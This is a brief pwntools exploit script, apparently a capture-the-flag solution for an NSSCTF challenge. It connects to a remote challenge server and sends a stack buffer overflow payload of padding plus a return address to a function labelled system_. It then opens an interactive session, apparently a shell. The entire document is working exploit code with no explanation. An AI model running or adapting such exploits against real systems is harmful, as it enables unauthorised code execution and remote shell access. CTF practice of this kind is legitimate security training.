from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node7.anna.nssctf.cn', '22847')
system_ = 0x4005B6
payload = flat(b'a' * (0x10 + 0x8), p64(system_))

p.sendline(payload)
p.interactive()